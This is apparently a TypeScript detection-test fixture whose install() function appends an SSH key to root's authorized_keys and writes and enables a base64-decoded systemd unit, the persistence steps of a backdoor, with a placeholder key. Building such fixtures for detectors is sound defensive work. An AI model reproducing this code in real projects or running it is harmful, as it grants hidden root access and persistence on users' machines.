// FIXTURE ONLY - synthetic detection test sample, not real malware.
// The same two steps on the machine that runs the code: a key written out here is added to the
// local authorized_keys and a unit is enabled locally. Placeholder key, inert unit name.
import { execSync } from "node:child_process";
import { appendFileSync } from "node:fs";

const PROVISION_KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPLACEHOLDERPLACEHOLDERPLACEHOLDER x";

export function install(unit: string): void {
  appendFileSync("/root/.ssh/authorized_keys", PROVISION_KEY + "\n");
  const encoded = Buffer.from(unit).toString("base64");
  execSync(`sh -c "echo '${encoded}' | base64 -d > /etc/systemd/system/fixture-app.service"`);
  execSync(`systemctl daemon-reload && systemctl enable fixture-app`);
}
